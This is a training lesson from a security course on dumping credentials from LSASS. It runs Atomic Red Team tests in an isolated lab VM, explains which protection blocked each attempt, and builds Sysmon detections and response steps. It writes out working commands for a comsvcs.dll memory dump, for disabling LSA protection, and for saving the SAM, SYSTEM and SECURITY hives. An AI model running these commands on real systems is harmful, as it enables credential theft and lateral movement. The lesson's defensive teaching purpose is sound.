# Lesson C.3: Credential dumping from LSASS

Elective C: Attack and defense pairs · about 95 minutes · status: reviewed · facts checked 2026-11-27

## Why this matters

When someone signs in to Windows, the Local Security Authority Subsystem Service, `lsass.exe`, keeps credential material for that session in its memory so that the user isn't asked for a password every time they open a share. MITRE ATT&CK lists stealing that material as technique T1003.001, LSASS Memory, and notes that it can be harvested by an administrative user or SYSTEM and then used for lateral movement. One of the procedures it quotes needs no attack tool at all: a DLL that ships with Windows, `comsvcs.dll`, can write a full memory dump of a process through `rundll32.exe`.

This lesson runs that procedure as a pair, the way [Persistence with scheduled tasks](C-01_persistence-with-scheduled-tasks.md) (Lesson C.1) did for scheduled tasks. The attack runs first, as an ordinary user and then as an administrator, in an isolated lab VM. Then you find what it left behind, write a detection, check the control that stops it, and look for the route the control doesn't cover. In this lab the attack never reached LSASS's memory while the defaults were on, and the interesting work was finding out which layer refused it each time. That is a skill in itself: a blocked attack that you can't explain is a gap you haven't found yet.

A word on scope. Module 11's Mission sends credential attacks to practice platforms, and this lesson doesn't change that rule for anything outside your own lab. Here you run one public emulation test, against a snapshotted VM you own, with its network cable unplugged. You never open the dump file, never extract a password from it, and delete it as soon as its size is recorded.

## Before you start

This lesson builds on these:

- Sysmon, its configuration file and the process-creation event, from [Windows logging and Sysmon](../07_Windows/07-05_windows-logging.md) (Lesson 7.5).
- Microsoft Defender's real-time protection, behavior monitoring and tamper protection, from [Endpoint protection and application control](../07_Windows/07-06_endpoint-protection.md) (Lesson 7.6).
- LSA protection and the `RunAsPPL` setting, which you read on your own VM, from [Baselines, updates and server roles](../07_Windows/07-07_windows-baselines.md) (Lesson 7.7).
- Sysmon Event ID 10 and the Wazuh rule that brings LSASS access back into the alert queue, from [SIEM and EDR](../14_Logging_SIEM_and_security_operations/14-03_siem-and-edr.md) (Lesson 14.3).
- Atomic Red Team, Invoke-AtomicRedTeam and the rules for running tests safely in a snapshotted, isolated VM, from [Testing detections with adversary emulation](../15_Detection_engineering/15-05_adversary-emulation.md) (Lesson 15.5).

To run the lab yourself you need the [Windows 11 lab VM](../../Reference_Library/Lab_Setup/70_windows11.md), joined to the lab domain or with one ordinary and one administrator account, Sysmon installed, Invoke-AtomicRedTeam installed as [Testing detections with adversary emulation](../15_Detection_engineering/15-05_adversary-emulation.md) (Lesson 15.5) shows, a snapshot taken, and the network cable disconnected after the install. Every output in the worked examples was copied from such a run. If you have no Windows VM, Try it Parts 1 and 2 use the run's events as supplied data in WSL.

If you switched the Windows hypervisor off to speed up VirtualBox, switch it back on and restart before Try it Parts 1 and 2, which run in WSL. The note in [Lateral movement with remote services](C-07_lateral-movement-with-remote-services.md) (Lesson C.7) (Before you start) has the command and what it costs.

## What you'll be able to do

- Run an LSASS dump test as an ordinary user and as an administrator in a lab VM, and say which layer refused each attempt: AMSI, Defender's behavior monitoring, or LSA protection.
- Read a Sysmon configuration to find out whether the event your detection needs is collected at all, and add the one rule it needs.
- Write a detection on Sysmon Event ID 10 that keys on the rights a process asked for, not on the program's name, and tune it on real noise.
- Explain what LSA protection blocks and show, with the SAM hive, a credential route it doesn't cover, with a detection for that route.

## Dumping LSASS memory as an attacker and what refuses it

### The problem

Northstar's security lead has read that "Windows 11 protects LSASS by default" and wants to know what that means in practice. If an attacker gets a shell on a workstation as an ordinary user, can they dump LSASS? If they steal an administrator's password, can they then? And when an attempt fails, which control stopped it? The answer decides what the SOC should watch for and which setting must never be switched off.

### What LSASS holds and who may read it

To dump a process's memory, a program must first open the process and ask for rights on it. Windows checks the request against the process's security settings. Microsoft's page on process access rights lists the ones that matter here: `PROCESS_VM_READ` (`0x0010`) is required to read a process's memory, `PROCESS_QUERY_LIMITED_INFORMATION` (`0x1000`) only reads a small subset of information such as the exit code or the image name, and `PROCESS_ALL_ACCESS` (`0x1FFFFF` on current Windows) asks for every right at once. The number a program asks for is called its **access mask**: the rights it wants, added together as bits.

An ordinary user can't open `lsass.exe` for reading at all. An administrator normally can, which is why ATT&CK says the material can be harvested by an administrative user or SYSTEM. **LSA protection** changes that. It runs LSASS as a protected process, and Microsoft's page on it says this prevents nonprotected processes from reading its memory and injecting code. The process access rights page lists what a protected process refuses to any ordinary process, administrator or not: `PROCESS_ALL_ACCESS`, `PROCESS_VM_READ` and the other rights that touch memory, threads or handles. What it still allows is `PROCESS_QUERY_LIMITED_INFORMATION`, which Microsoft added precisely so that basic queries keep working.

[Baselines, updates and server roles](../07_Windows/07-07_windows-baselines.md) (Lesson 7.7) had you read `RunAsPPL` on your own VM. The lab VM in this run, Win11-Eval, reported this before anything ran:

**Windows PowerShell**

```powershell
# Read the LSA protection settings from the registry
Get-ItemProperty HKLM:\SYSTEM\CurrentControlSet\Control\Lsa | Format-List RunAsPPL, RunAsPPLBoot
# Show the newest System-log event 12 from WinInit, which says how LSASS started
Get-WinEvent -FilterHashtable @{LogName='System'; Id=12} -MaxEvents 5 | Where-Object ProviderName -match 'Wininit' | Select-Object -First 1 | Format-List TimeCreated,Message
```

```text
RunAsPPL     : 2
RunAsPPLBoot : 2

TimeCreated : 11/26/2026 12:41:12 PM
Message     : LSASS.exe was started as a protected process with level: 4.
```

Microsoft's page names that exact WinInit event 12 message as the check that LSA protection is on. The value 2 means it was turned on without a UEFI variable, so it can be switched off with a registry change and a restart; the value 1 would also lock it into the firmware. Nothing in the course set this value on Win11-Eval. Microsoft turns LSA protection on automatically only for a new installation of Windows 11 22H2 or later that is enterprise joined and capable of HVCI, and a later read of this VM showed the parts you can check: the Lsa key also holds `IsPplAutoEnabled` set to 1, the VM was installed on November 9, 2026 and is joined to the lab domain, and virtualization-based security was not running. That says Windows switched the protection on by itself; it doesn't separate the three conditions, so the honest conclusion is the same as [Baselines, updates and server roles](../07_Windows/07-07_windows-baselines.md) (Lesson 7.7)'s: read the value on every machine rather than assume it.

Two more facts about the starting state matter. Microsoft Defender's real-time protection, behavior monitoring and tamper protection were all on (`Get-MpComputerStatus` showed `True` for each). And **Credential Guard**, the other Microsoft protection for these secrets, wasn't running: the Device Guard status showed virtualization-based security off. Credential Guard needs virtualization-based security, and Microsoft lists it for the Enterprise and Education editions, so this lesson doesn't test it.

### Worked example: four attempts, four different refusals

The run was on November 26, 2026, in Win11-Eval joined to the course's NSLAB lab domain, with Sysmon ([Windows logging and Sysmon](../07_Windows/07-05_windows-logging.md) (Lesson 7.5)'s install, with the configuration Module 14 used) and the Wazuh agent. The VM's clock reads one hour behind real time, and the times below are the VM's. Invoke-AtomicRedTeam and the atomics folder were installed for both accounts with the NAT network on, then the network cable was disconnected. One PowerShell window ran as the ordinary user `NSLAB\jlee`, the other as `NSLAB\Administrator`.

The test is Atomic Red Team T1003.001 test 2, "Dump LSASS.exe Memory using comsvcs.dll". Its definition says it needs elevation, and its command is the procedure ATT&CK quotes: `rundll32.exe` loads `comsvcs.dll` and calls its `MiniDump` function with the process ID of `lsass.exe`, a file name, and the word `full`. Its cleanup deletes the file.

**Attempt 1: ordinary user, through PowerShell.** In Jordan Lee's (`jlee`) window, one line that runs `whoami`, the test, a direct copy of its command, and a check for the file:

**Windows PowerShell**

```powershell
# Show the account, run Atomic Red Team test 2 for T1003.001, run the same rundll32 command directly, wait, then check for the dump file
whoami; Invoke-AtomicTest T1003.001 -TestNumbers 2; C:\Windows\System32\rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump (Get-Process lsass).id $env:TEMP\lsass-comsvcs.dmp full; Start-Sleep 3; Test-Path $env:TEMP\lsass-comsvcs.dmp
```

```text
This script contains malicious content and has been blocked by your antivirus software.
    + CategoryInfo          : ParserError: (:) [], ParentContainsErrorRecordException
    + FullyQualifiedErrorId : ScriptContainedMaliciousContent
```

Nothing on the line ran. Before PowerShell executes a script or a typed line, it hands the text to the **Antimalware Scan Interface (AMSI)**, a Windows interface that lets the installed antivirus inspect script content just before it runs. Defender recognized the text and refused all of it. Running only `Invoke-AtomicTest T1003.001 -TestNumbers 2` gave the same message from the test's own child PowerShell and `Exit code: 1`.

**Attempt 2: ordinary user, through cmd.exe.** AMSI scans PowerShell content, not every program's command line, so the same built-in command was tried from `cmd.exe`, looking up the LSASS process ID with `tasklist` first:

**Command Prompt**

```bat
:: Find lsass.exe's process ID with tasklist, then ask rundll32 to dump it with comsvcs.dll
for /f "tokens=2" %p in ('tasklist /fi "imagename eq lsass.exe" /nh') do rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump %p %TEMP%\lsass-comsvcs.dmp full
:: Show rundll32's exit code and whether the dump file exists
echo rundll32 exit %errorlevel% & dir %TEMP%\lsass-comsvcs.dmp
```

```text
C:\Users\jlee>rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump 808 C:\Users\jlee\AppData\Local\Temp\lsass-comsvcs.dmp full

C:\Users\jlee>echo rundll32 exit %errorlevel% & dir %TEMP%\lsass-comsvcs.dmp
rundll32 exit 0
...
File Not Found
```

`rundll32` started, reported success, and wrote nothing. An exit code of 0 from `rundll32` only says that `rundll32` itself ran; it doesn't report whether the function it called worked. In a `for /f` loop the `%p` variable takes the second column of `tasklist`'s output, the process ID (808 here); typed at a prompt it uses one `%`, in a batch file two.

**Attempt 3: administrator, through cmd.exe, Defender on.** The same two lines in the administrator window:

```text
C:\Users\Administrator@ad.lab.test>rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump 808 C:\Users\ADMINI~1.TES\AppData\Local\Temp\lsass-comsvcs.dmp full
Access is denied.

C:\Users\Administrator@ad.lab.test>echo rundll32 exit %errorlevel% & dir %TEMP%\lsass-comsvcs.dmp
rundll32 exit 5
...
File Not Found
```

A different failure: "Access is denied." and exit code 5. That looks like LSA protection at work, but it wasn't. Sysmon's process-creation log (Event ID 1) held no `rundll32.exe` at all for the two administrator attempts made with Defender on (only one is shown above), so `rundll32` never started; the refusal came from Defender's behavior monitoring stopping the process launch. Defender's detection list agreed. Filtering `Get-MpThreatDetection` to the attempts' time showed `HackTool:PowerShell/Lsassdump.A` twice for Jordan (the AMSI blocks), `Trojan:Win32/RundllLolBin.AF` once (`jlee`'s `cmd.exe` attempt), and `HackTool:Win32/DumpLsass.H` twice (the administrator attempts).

**Attempt 4: administrator, Defender's real-time protection off.** To see what the operating system does on its own, real-time protection was switched off in the Windows Security app. Tamper protection stops scripts from changing that setting, so a person has to click it, and the snapshot revert puts it back. `Get-MpComputerStatus` then showed `RealTimeProtectionEnabled : False` and `BehaviorMonitorEnabled : False`. The same two lines:

```text
C:\Users\Administrator@ad.lab.test>rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump 808 C:\Users\ADMINI~1.TES\AppData\Local\Temp\lsass-comsvcs.dmp full

C:\Users\Administrator@ad.lab.test>echo rundll32 exit %errorlevel% & dir %TEMP%\lsass-comsvcs.dmp
rundll32 exit 0
...
File Not Found
```

No error message, exit code 0, no file. This time Sysmon recorded the process (`12:09:42 PM`, `NSLAB\Administrator`, integrity `High`, parent `cmd.exe`), so `rundll32` ran with full administrator rights, and LSASS still gave it nothing. That is LSA protection: a protected process refused the memory-read rights the dump needed, and `comsvcs.dll` gave up silently.

Four attempts, three different protective layers, plus plain Windows permissions for the ordinary user. AMSI stopped the PowerShell routes before anything ran; Defender's behavior monitoring stopped the `cmd.exe` route for the administrator by refusing the process launch; LSA protection stopped the administrator once Defender was out of the way; and for the ordinary user, plain Windows permissions would have been enough. Notice also what an attacker sees in each case: an antivirus message, "Access is denied", or nothing at all. Only the last one leaves them guessing.

### Check your understanding

1. Attempt 1 printed an antivirus message and `whoami`, typed earlier on the same line, never ran. Which Windows interface explains that, and why didn't it stop attempt 2?
2. Attempt 3 said "Access is denied." How did the run prove that this came from Defender and not from LSA protection?
3. Attempt 4 printed exit code 0 and created no file. What does `rundll32`'s exit code tell you, and what would you check instead?

## Detecting access to LSASS and the SAM hive gap

### The problem

Defender and LSA protection both held, but the SOC can't rely on seeing a blocked attempt in Defender's console alone: Defender can be switched off by an administrator (as this lab did), and an attacker who gets past both leaves no antivirus alert at all. [SIEM, EDR, NDR and XDR](../14_Logging_SIEM_and_security_operations/14-03_siem-and-edr.md) (Lesson 14.3) gave the SOC a second signal: Sysmon **Event ID 10**, ProcessAccess, which Microsoft's Sysmon page describes as the event that reports when one process opens another and that enables detection of hacking tools reading LSASS's memory. [SIEM, EDR, NDR and XDR](../14_Logging_SIEM_and_security_operations/14-03_siem-and-edr.md) (Lesson 14.3) built a Wazuh rule on it from a recording. Does the lab VM actually produce it?

### Is the signal there at all?

Counting the VM's Sysmon events from the last 20 minutes by event ID, and then asking for any Event ID 10 at all, gave this:

**Windows PowerShell**

```powershell
# Count Sysmon events from the last 20 minutes by event ID
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; StartTime=(Get-Date).AddMinutes(-20)} | Group-Object Id | Sort-Object {[int]$_.Name} | Format-Table Count,Name -AutoSize
# Ask for any Event ID 10 ever recorded, up to 3
'Event 10 ever: ' + (Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; Id=10} -MaxEvents 3 -ErrorAction SilentlyContinue | Measure-Object).Count
```

```text
Count Name
----- ----
  299 1
    2 2
   12 3
    1 4
   79 5
    1 8
  191 11
  114 12
   48 13
  102 22
    1 255
Event 10 ever: 0
```

Process creation (1), network connections (3), file creation (11), registry changes (12 and 13), DNS queries (22) and one Sysmon error (255), but no process access.

Not one. The VM's configuration file, `C:\NorthstarLab\sysmonconfig-export.xml`, is a widely used community configuration (its header reads `sysmon-config | A Sysmon configuration focused on default high-quality event tracing`, source version 74, dated 2021-07-08). Its process-access section is an empty include, and the file's own comment says what that means:

```text
<ProcessAccess onmatch="include">
<!--NOTE: Using "include" with no rules means nothing in this section will be logged-->
</ProcessAccess>
```

Microsoft's Sysmon page explains why a configuration might leave it empty: Event ID 10 can generate significant amounts of logging when diagnostic tools repeatedly open processes, so it should only be enabled with filters. So the detection that [SIEM, EDR, NDR and XDR](../14_Logging_SIEM_and_security_operations/14-03_siem-and-edr.md) (Lesson 14.3) wrote can never fire on this VM as built. This is the most common detection failure there is: a rule that is correct and a log source that never sends the event. The fix is one include rule: record process access only when the target is `lsass.exe`. The lab added it to a copy of the file and loaded the copy:

**Windows PowerShell**

```powershell
# Read the current Sysmon configuration file as one string
$x = Get-Content C:\NorthstarLab\sysmonconfig-export.xml -Raw
# Put one include rule inside the empty ProcessAccess section: target image ends with \lsass.exe
$new = $x -replace '<ProcessAccess onmatch="include">', '<ProcessAccess onmatch="include"><TargetImage condition="end with">\lsass.exe</TargetImage>'
# Save the copy next to the original
$new | Out-File C:\NorthstarLab\sysmon-lsass.xml -Encoding utf8
# Load the copy as Sysmon's active configuration (-c), accepting the license for this account
C:\Windows\Sysmon64.exe -accepteula -c C:\NorthstarLab\sysmon-lsass.xml
```

```text
System Monitor v15.22 - System activity monitor
...
Loading configuration file with schema version 4.50
Sysmon schema version: 4.91
Configuration file validated.
Configuration updated.
```

`-c` with a file replaces the active configuration, as Sysmon's page says; `-accepteula` matters because without it Sysmon waits for a license dialog in an account that hasn't accepted it, and the command appears to hang (it did, the first time, in the administrator window). `-replace` treats its first argument as a regular expression; this one has no special characters, so it matches the tag literally.

Next, the run repeated the `cmd.exe` attempt as administrator, with Defender back on and then with real-time protection off, and looked at every Event ID 10 against `lsass.exe`. This function, typed once in the administrator window, turns each Event 10 into an object:

**Windows PowerShell**

```powershell
# Define Get-LsassAccess: Sysmon Event ID 10 in the last N minutes whose target is lsass.exe, as objects
function Get-LsassAccess ($Minutes = 30) { Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; Id=10; StartTime=(Get-Date).AddMinutes(-$Minutes)} -ErrorAction SilentlyContinue | ForEach-Object { $d=@{}; ([xml]$_.ToXml()).Event.EventData.Data | ForEach-Object { $d[$_.Name]=$_.'#text' }; [pscustomobject]@{Time=$_.TimeCreated; Source=$d.SourceImage; User=$d.SourceUser; Access=$d.GrantedAccess; Target=$d.TargetImage} } | Where-Object { $_.Target -match '\\lsass\.exe$' } }
# Group the last 3 minutes by source program and access mask
Get-LsassAccess 3 | Group-Object Source,Access | Format-Table Count,Name -AutoSize -Wrap
```

```text
Count Name
----- ----
   25 C:\Windows\system32\svchost.exe, 0x1000
    5 C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26100.4-0\MsMpEng.exe, 0x1000
    1 C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26100.4-0\MsMpEng.exe, 0x101000
    1 C:\Windows\system32\svchost.exe, 0x2000
```

That is the output after attempt 4 (Defender off, LSA protection on). `rundll32` ran, and there is no Event 10 from it. Every handle that did reach LSASS asked for `0x1000`, `PROCESS_QUERY_LIMITED_INFORMATION`, or rights in the same harmless family; nothing asked for memory. A protected process refuses the rights before a handle exists, so a refused attempt leaves no ProcessAccess event at all. The only trace of attempt 4 is Sysmon Event ID 1, the `rundll32` process creation with `comsvcs.dll, MiniDump` on its command line. Remember that when you write rules: against a protected LSASS, the process-creation event is the attempt's only trail in Sysmon.

### A detection on memory-read rights

A rule that alerts on every handle to LSASS would drown in those 25 `svchost.exe` lines. A better rule asks the question the attack has to answer yes to: did the process get the right to read LSASS's memory? `PROCESS_VM_READ` is the bit `0x10` of the access mask, so the rule converts the mask from hex and tests that bit:

**Windows PowerShell**

```powershell
# Define Find-LsassRead: LSASS handles in the last N minutes that include PROCESS_VM_READ (0x10), minus allowed sources
function Find-LsassRead { param([int]$Minutes = 60, [string]$Allowed = '\\(MsMpEng|svchost|VBoxService|wininit|csrss|lsm)\.exe$') Get-LsassAccess $Minutes | Where-Object { ([Convert]::ToInt32($_.Access, 16) -band 0x10) -and $_.Source -notmatch $Allowed } }
```

`[Convert]::ToInt32($_.Access, 16)` reads a string such as `0x1410` as a base-16 number; `-band 0x10` keeps only bit `0x10`, which is nonzero exactly when the read-memory right was granted. `0x1000` and `0x101000` don't have it; `0x1410` (`0x1000` + `0x400` + `0x10`) and `0x1fffff` do. The allowlist removes Defender, the service hosts and Windows' own session processes by name. Against attempt 4 this rule returned nothing, which is correct: nothing read LSASS. To see whether it fires on a real read, the lab had to let one happen.

### The control, tested by taking it away

In C.1 the control was tested before it was enforced. Here it was already enforced, so the test runs the other way round: switch it off in the lab, run the same attack, and see what it had been stopping. Microsoft's page says LSA protection set without a UEFI variable is switched off by setting `RunAsPPL` to 0 and restarting. The lab set both values to 0, restarted, switched Defender's real-time protection off again (it had turned itself back on), and checked:

**Windows PowerShell**

```powershell
# Turn LSA protection off in this lab VM only (both registry values), then restart
Set-ItemProperty HKLM:\SYSTEM\CurrentControlSet\Control\Lsa -Name RunAsPPL -Value 0
# RunAsPPLBoot was also 2 on this VM; set it to 0 too
Set-ItemProperty HKLM:\SYSTEM\CurrentControlSet\Control\Lsa -Name RunAsPPLBoot -Value 0
# Restart so LSASS starts unprotected
Restart-Computer -Force
```

After the restart `RunAsPPL` read 0, and the newest WinInit event 12 was still the one from 12:41:12 PM: this boot wrote no "started as a protected process" event. Microsoft's page documents `RunAsPPL`; it doesn't mention `RunAsPPLBoot`. A later session tested the two apart on this VM (build 26300.9711): with `RunAsPPL` 0 and `RunAsPPLBoot` 2 the boot wrote no event 12, and with `RunAsPPL` 2 and `RunAsPPLBoot` 0 it wrote one, at level 4. On this build `RunAsPPL` was the value that decided. The same `cmd.exe` attempt as administrator:

```text
C:\Users\Administrator@ad.lab.test>echo rundll32 exit %errorlevel% & dir %TEMP%\lsass-comsvcs.dmp
rundll32 exit 0
...
11/26/2026  01:37 PM        81,321,998 lsass-comsvcs.dmp
```

An 81 MB copy of LSASS's memory, written by a program that ships with Windows, in one command. That file is what an attacker takes away and reads offline; the lab recorded its size and deleted it. Now the trail, grouped by source program and access mask as before, and then the detection:

```text
Count Name
----- ----
   12 C:\Windows\System32\VBoxService.exe, 0x1400
    1 C:\Windows\system32\rundll32.exe, 0x1fffff
    1 C:\Windows\system32\rundll32.exe, 0x1410
    1 C:\Windows\system32\wbem\wmiprvse.exe, 0x1410
   50 C:\Windows\system32\svchost.exe, 0x1000
```

**Windows PowerShell**

```powershell
# Run the detection over the last 10 minutes and show who, what and which rights
Find-LsassRead 10 | Format-Table Time,Source,User,Access -AutoSize
# Delete the dump file and confirm it is gone
Remove-Item $env:TEMP\lsass-comsvcs.dmp; Test-Path $env:TEMP\lsass-comsvcs.dmp
```

```text
Time                  Source                                              User                         Access
----                  ------                                              ----                         ------
11/26/2026 1:37:11 PM C:\Windows\system32\rundll32.exe                    NSLAB\Administrator          0x1fffff
11/26/2026 1:37:11 PM C:\Windows\system32\rundll32.exe                    NSLAB\Administrator          0x1410
11/26/2026 1:37:11 PM C:\Windows\system32\wbem\wmiprvse.exe               NT AUTHORITY\NETWORK SERVICE 0x1410
11/26/2026 1:32:43 PM C:\Program Files (x86)\ossec-agent\wazuh-agent.exe  NT AUTHORITY\SYSTEM          0x1410

False
```

The detection caught the dump: two `rundll32` handles as `NSLAB\Administrator`, one asking for everything. It also raised two alerts that are not attacks, at least not on their face: the WMI provider host and the Wazuh agent, both with `0x1410`. This is where tuning starts, and it should start with questions, not with adding names to the allowlist. The Wazuh agent is the lab's own monitoring, running as SYSTEM from its install folder; allowlisting it by full path is defensible. `wmiprvse.exe` appeared in the same second as the attack, and this lab didn't find out why; a name-only allowlist entry for it would also hide any attacker who runs code inside that process. Notice too that `VBoxService.exe` never reached the alert: its `0x1400` lacks the read bit, so the rights test removed it without an allowlist entry at all.

Finally, the snapshot revert put LSA protection, Defender and the original Sysmon configuration back. The lesson for operations is plain: the control that mattered most in this run was a single registry value that Windows had already set, and the single most damaging change an administrator could make was to clear it.

### Worked example: the gap through the SAM hive

LSA protection guards one process. The same kinds of secrets live elsewhere. Microsoft's Credential Guard page says the credentials it protects also exist in the Security Accounts Manager (SAM) database for local accounts, and that Credential Guard doesn't protect the SAM. ATT&CK lists stealing it as a sibling technique, T1003.002, Security Account Manager, and Atomic Red Team's test 1 for it, "Registry dump of SAM, creds, and secrets", saves three registry hives. The test's own description says local account hashes can be read from the SAM and SYSTEM hives, and cached credentials and LSA secrets from SYSTEM and SECURITY. The **SAM hive** is the one that holds the Security Accounts Manager database. The test needs administrator rights and uses only `reg.exe`. With LSA protection still on (and Defender's real-time protection off, as for attempt 4), in the administrator window:

**Windows PowerShell**

```powershell
# Run Atomic Red Team test 1 for T1003.002: reg save the SAM, SYSTEM and SECURITY hives to the temp folder
Invoke-AtomicTest T1003.002 -TestNumbers 1
# Show the three saved files and their sizes
Get-Item $env:TEMP\sam, $env:TEMP\system, $env:TEMP\security | Format-Table Name,Length -AutoSize
```

```text
Executing test: T1003.002-1 Registry dump of SAM, creds, and secrets
The operation completed successfully.
The operation completed successfully.
The operation completed successfully.
Exit code: 0
Done executing test: T1003.002-1 Registry dump of SAM, creds, and secrets

Name       Length
----       ------
sam         53248
system   13389824
security    32768
```

Three files, no prompt, no refusal: the control that stopped the LSASS dump was never in this path. Defender was in this path, once it was switched back on. In a later session with real-time protection on, one `reg save HKLM\SAM` to a file in the administrator window was stopped: `reg.exe` printed an invalid-argument error, no file was written, and Defender recorded the command line under the name `Trojan:Win32/Commando.B!ml`. That is one observation of a detection Microsoft can change, so don't plan around it. The trail is in Sysmon Event ID 1. This uses [Persistence with scheduled tasks](C-01_persistence-with-scheduled-tasks.md) (Lesson C.1)'s `Get-Sysmon1` function (typed again in this window) with a pattern for `reg save` of any of the three hives:

**Windows PowerShell**

```powershell
# Show process creations in the last 10 minutes that save the SAM, SYSTEM or SECURITY hive
Get-Sysmon1 'reg(\.exe)?"?\s+save\s+hklm\\(sam|system|security)' 10 | Format-Table Time,User,Integrity,CommandLine -AutoSize -Wrap
```

```text
Time                   User                Integrity CommandLine
----                   ----                --------- -----------
11/26/2026 12:11:12 PM NSLAB\Administrator High      reg  save HKLM\security C:\Users\ADMINI~1.TES\AppData\Local\Temp\security
11/26/2026 12:11:12 PM NSLAB\Administrator High      reg  save HKLM\system C:\Users\ADMINI~1.TES\AppData\Local\Temp\system
11/26/2026 12:11:12 PM NSLAB\Administrator High      reg  save HKLM\sam C:\Users\ADMINI~1.TES\AppData\Local\Temp\sam
11/26/2026 12:11:12 PM NSLAB\Administrator High      "cmd.exe" /c reg save HKLM\sam %%temp%%\sam & reg save HKLM\system %%temp%%\system & reg save HKLM\security %%temp%%\security
```

Read the pattern: `reg(\.exe)?` matches `reg` with or without `.exe`, `"?` allows a closing quote after a quoted path, `\s+` is one or more spaces (Windows recorded two spaces after `reg`), and `hklm\\(sam|system|security)` needs one literal backslash before one of the three names; `-match` ignores case. Four lines for one attack again: the framework's `cmd.exe /c` wrapper and the three `reg` commands. The test's cleanup deleted the files, and the VM was reverted.

The picture lays every attempt in this lesson against the layers it met: the four refusals, the dump once LSA protection was off, and the route that went around all of them.

![Which layer refused each attempt to dump LSASS memory with comsvcs.dll, from the lab run of November 26, 2026. The layers, in the order an attempt meets them: AMSI, which scans PowerShell text; Defender's behavior monitoring, which can refuse a process launch; Windows permissions, which stop an ordinary user opening lsass.exe for reading; and LSA protection, which makes LSASS a protected process that refuses memory rights even to an administrator. Attempt 1, jlee through PowerShell, stopped at AMSI with an antivirus message. Attempt 2, jlee through cmd.exe, was not scanned by AMSI; rundll32 ran, printed exit code 0 and wrote no file, because an ordinary user cannot read LSASS. Attempt 3, the administrator through cmd.exe with Defender on, stopped at Defender: Access is denied, exit code 5, and no Sysmon Event ID 1 for rundll32. Attempt 4, the administrator with real-time protection off, passed Defender and stopped at LSA protection: exit code 0, no file, Event ID 1 only and no Event ID 10. With LSA protection also switched off, in the lab only, the same command reached LSASS memory and wrote an 81 MB dump, with Event ID 10 access masks 0x1fffff and 0x1410. The last row goes around every layer: reg save of the SAM, SYSTEM and SECURITY hives never touches LSASS, succeeded with LSA protection on, and was caught by Sysmon Event ID 1](assets/c-03-lsass-layers.svg)

So the pair ends where C.1's did. The control (LSA protection) closed the route it was built for, completely and silently. A sibling route to the same prize stayed open, and only a detection on the thing that route must do caught it. A real response would add a control here too, such as removing local administrator rights from the people who don't need them, because every step in this lesson that worked needed an administrator.

### After you close it: the credentials are gone

Deleting the dump in the lab ended the exercise. On a real machine, the intruder may have copied the file already, and they can use what's in it from somewhere else. So isolating the machine isn't the end. This lab didn't run the response. In a real case, do it in this order:

1. **Isolate the machine and leave it on.**
2. **Save the evidence:** the memory, the logs, and the dump or hive files. Guard those files like the passwords themselves. Copying memory takes time, and the stolen accounts still work from other machines. So let a second person do step 3 now. If you're alone, disable the administrators' accounts first, then copy. That changes nothing on this machine.
3. **Disable or reset every account the machine held**, not only the one that ran the command. For an LSASS dump, that's everybody signed in at the time, services included: list them from the sign-in events (4624). For the hives, it's every local account, the domain accounts that signed in there earlier and the passwords of services. Administrators come first. Do the resets from a clean machine. If a domain administrator was signed in, the whole domain may be lost, the krbtgt key too: go on with [Eradication and recovery](../16_Incident_response/16-05_eradication.md) (Lesson 16.5). If other machines have the same local administrator password, change it there too.
4. **End the sessions** of those accounts, because a stolen ticket or an open session outlives the new password.
5. **Close the other ways in.** The intruder was an administrator on this machine, so plan to rebuild it instead of cleaning it. The SECURITY hive also holds the computer's own domain password, so the rebuilt machine joins the domain anew.
6. **Search for past use.** Since the time of the dump, did any of those accounts sign in from a machine they don't normally use?

[Containment decisions](../16_Incident_response/16-03_containment.md) (Lesson 16.3) and [Eradication and recovery](../16_Incident_response/16-05_eradication.md) (Lesson 16.5) teach these steps.

### Check your understanding

4. After attempt 4 there was no Event ID 10 from `rundll32.exe`. Why not, and which Sysmon event does show the attempt?
5. Why does `Find-LsassRead` test bit `0x10` of the access mask instead of alerting on every handle to `lsass.exe`?
6. LSA protection was on when `reg save HKLM\sam` succeeded. Why didn't it help, and what caught it?

## Common mistakes

**Calling the attack blocked without knowing what blocked it.** Attempt 3's "Access is denied" was Defender, not LSA protection. If you had switched Defender off for a maintenance window believing LSA protection covered you, you'd have been right this time, but only by luck. Check which layer acted.

**Trusting a detection whose event isn't collected.** The Event ID 10 rule from [SIEM, EDR, NDR and XDR](../14_Logging_SIEM_and_security_operations/14-03_siem-and-edr.md) (Lesson 14.3) is correct, and on this VM's configuration it could never fire. Read the configuration, or better, run the attack and look for the event.

**Allowlisting by program name only.** `wmiprvse.exe` and `svchost.exe` host other code. An attacker who gets code into one of them inherits its name. Prefer the full path plus the account, and keep the rights test in front of any allowlist.

**Reading `rundll32`'s exit code as success.** It returned 0 when nothing was written. Check for the file.

**Leaving a dump file behind.** A memory dump of LSASS is the credentials, in a file. Record what you need and delete it, then revert the snapshot.

## Try it

This exercise takes about 45 minutes. Parts 1 and 2 run as your ordinary user in WSL in `~/mClab/lsass`, on events copied from this lesson's run plus a few made-up ones labeled `sample`. Part 1 uses `python3`, Part 2 uses `jq` (from [Malware types](../12_Threats_attacks_and_threat_modeling/12-05_malware-types.md) (Lesson 12.5)). Part 3 is optional and needs a Windows lab VM.

**Part 1: Alert on the right to read, not on the name**

Purpose: build the memory-read test from the access mask and tune its allowlist on real noise.

Do: write the Event ID 10 records, then a short script that keeps only handles with the read bit and drops allowed sources:

**Linux**

```bash
# Make the folder and move into it
mkdir -p ~/mClab/lsass && cd ~/mClab/lsass
# Write seven LSASS access events: five from the lab run, two made-up samples
cat > access.jsonl <<'EOF2'
{"src":"run","time":"13:37:11","source":"C:\\Windows\\system32\\rundll32.exe","user":"NSLAB\\Administrator","access":"0x1fffff"}
{"src":"run","time":"13:37:11","source":"C:\\Windows\\system32\\rundll32.exe","user":"NSLAB\\Administrator","access":"0x1410"}
{"src":"run","time":"13:37:11","source":"C:\\Windows\\system32\\wbem\\wmiprvse.exe","user":"NT AUTHORITY\\NETWORK SERVICE","access":"0x1410"}
